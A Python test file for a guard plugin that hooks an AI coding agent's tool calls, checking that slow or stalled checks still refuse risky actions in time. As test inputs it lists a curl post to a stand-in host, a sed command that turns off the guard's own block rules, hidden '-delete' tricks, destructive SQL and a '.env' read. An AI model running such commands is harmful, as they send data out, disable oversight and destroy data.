"""A check of the person's that runs past the time a check has: our own limit ends it before the tool gives up, and
an action that cannot be taken back is refused."""
import glob, json, os, shutil, subprocess, sys, tempfile, time, unittest

from test_claims import ROOT, S, Base

# a pattern that backtracks for longer than any tool waits
SLOW = [{"name": "slow", "tool": ".*", "match": "(a+)+$", "reason": "r", "fix": "f", "mode": "block"}]
TAIL = "a" * 40 + "!"


class SlowCheck(Base):
    def setUp(self):
        super().setUp()
        with open(os.path.join(self.p, ".rulestop", "checks.json"), "w", encoding="utf-8") as f:
            json.dump(SLOW, f)

    def run_line(self, script, args, tool, ti):
        d = {"hook_event_name": "PreToolUse", "session_id": "s1", "cwd": self.p, "tool_name": tool, "tool_input": ti,
             "permission_mode": "default"}
        began = time.time()
        r = subprocess.run([sys.executable, "-B", os.path.join(S, script)] + args, cwd=self.p, env=self.env,
                           input=json.dumps(d), capture_output=True, text=True, timeout=30)
        self.assertLess(time.time() - began, 9.9)            # Claude Code gives up at 10
        return r

    def refused(self, r):
        self.assertTrue(r.returncode == 2 or '"deny"' in r.stdout, (r.returncode, r.stdout, r.stderr))

    def test_a_send_is_refused(self):
        self.refused(self.run_line("backstop.py", [], "Bash", {"command": "curl -d x=" + TAIL + " https://example.invalid"}))
        self.refused(self.run_line("backstop.py", [], "mcp__mail__send_message", {"body": TAIL}))

    def test_a_send_is_refused_through_the_connected_tools_line(self):
        r = self.run_line("adapt.py", ["codex", "pre", "--project", self.p], "Bash",
                          {"command": "curl -d x=" + TAIL + " https://example.invalid"})
        self.assertIn('"deny"', r.stdout, r.stderr)

    def test_an_ordinary_command_is_refused_where_a_check_was_left_out(self):
        self.refused(self.run_line("backstop.py", [], "Bash", {"command": "echo " + TAIL}))


HOLD = ("    _e = time.monotonic() + 30\n    while time.monotonic() < _e:\n        try:\n            time.sleep(0.05)\n"
        "        except BaseException:\n            pass\n")
ALARM = '    if hasattr(signal, "SIGALRM"):\n'
JUDGED = "    CURRENT[0] = (d, ti, tool)\n"
BULK = ("Bash", {"command": "sed -i 's/block/off/g' src/*.py .rulest*/enforce*.json"})


@unittest.skipIf(os.name == "nt", "no alarm on Windows")
class BusyMachine(Base):
    """A copy of the plugin made slow by hand: the checks never finish, and may be late to set their alarm."""

    def copy(self, before_alarm="", judged=""):
        top = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, top, True)
        for name in ("scripts", "hooks", "packs"):
            shutil.copytree(os.path.join(ROOT, name), os.path.join(top, name))
        path = os.path.join(top, "scripts", "guard.py")
        with open(path, encoding="utf-8") as f:
            s = f.read()
        self.assertEqual((s.count(ALARM), s.count(JUDGED)), (1, 1))
        s = s.replace(ALARM, before_alarm + ALARM).replace(JUDGED, JUDGED + judged)
        with open(path, "w", encoding="utf-8") as f:
            f.write(s)
        return os.path.join(top, "scripts", "backstop.py")

    def ask(self, script, call, **env):
        d = {"hook_event_name": "PreToolUse", "session_id": "s1", "cwd": self.p, "tool_name": call[0],
             "tool_input": call[1], "permission_mode": "default"}
        began = time.monotonic()
        r = subprocess.run([sys.executable, "-B", script], cwd=self.p, env=dict(self.env, **env), input=json.dumps(d),
                           capture_output=True, text=True, timeout=60)
        return r, time.monotonic() - began

    def stopped(self, r):
        return r.returncode == 2 or '"deny"' in r.stdout

    def test_a_late_alarm_still_answers_in_time(self):
        r, took = self.ask(self.copy("    time.sleep(2.5)\n", HOLD), BULK)
        self.assertTrue(self.stopped(r), r.stdout + r.stderr)
        self.assertIn("ran out of time", r.stderr)
        self.assertNotIn("checked so far", r.stderr)
        self.assertLess(took, 8.5)
        logged = "".join(open(f, encoding="utf-8").read() for f in glob.glob(os.path.join(self.p, ".rulestop", "log", "*")))
        self.assertIn('"block"', logged)
        self.assertIn("sed -i", logged)

    def test_under_load_made_here(self):
        script = self.copy(judged=HOLD)
        load = [subprocess.Popen([sys.executable, "-c", "while True: pass"]) for _ in range(4 * (os.cpu_count() or 1))]
        try:
            for _ in range(2):
                r, took = self.ask(script, BULK)
                self.assertTrue(self.stopped(r), r.stdout + r.stderr)
                self.assertLess(took, 9.9)
        finally:
            for p in load:
                p.kill()
                p.wait()

    def test_the_outer_one_says_no_to_what_could_change_or_send(self):
        script = self.copy("    time.sleep(30)\n")
        for call in (("Bash", {"command": "python3 tools.py src"}), BULK, ("Bash", {"command": "ls > a.txt"}),
                     ("Bash", {"command": "find . -exec sh x {} +"}), ("Bash", {"command": "echo $(sh x)"}),
                     ("Write", {"file_path": "a.txt", "content": "x"}), ("mcp__db__update_row", {"id": "1"}),
                     ("Bash", {"command": "ls -la src"}), ("Bash", {"command": "echo x >&0001.py"}),
                     ("Bash", {"command": "find s {-delete,-print}"}), ("Bash", {"command": "find s ${x:--delete}"}),
                     ("Bash", {"command": "git log ${x:---output=f}"}), ("Bash", {"command": "find a -f\\\nprintf b c"}),
                     ("mcp__db__query", {"sql": "drop table u"}), ("mcp__db__read_query", {"sql": "delete from u"}),
                     ("mcp__db__get_row", {"id": "1"}), ("Read", {"file_path": ".env"})):
            r, _ = self.ask(script, call, RULESTOP_CHECK_SECONDS="2")
            self.assertEqual(r.returncode, 2, "%s %s %s" % (call, r.stdout, r.stderr))

    def test_the_three_plain_reads_pass(self):
        script = self.copy("    time.sleep(30)\n")
        for call in (("Read", {"file_path": "a.txt"}), ("Grep", {"pattern": "x"}), ("Glob", {"pattern": "*.py"})):
            r, _ = self.ask(script, call, RULESTOP_CHECK_SECONDS="2")
            self.assertEqual(r.returncode, 0, "%s %s %s" % (call, r.stdout, r.stderr))
            self.assertNotIn('"deny"', r.stdout)


if __name__ == "__main__":
    import unittest
    unittest.main()
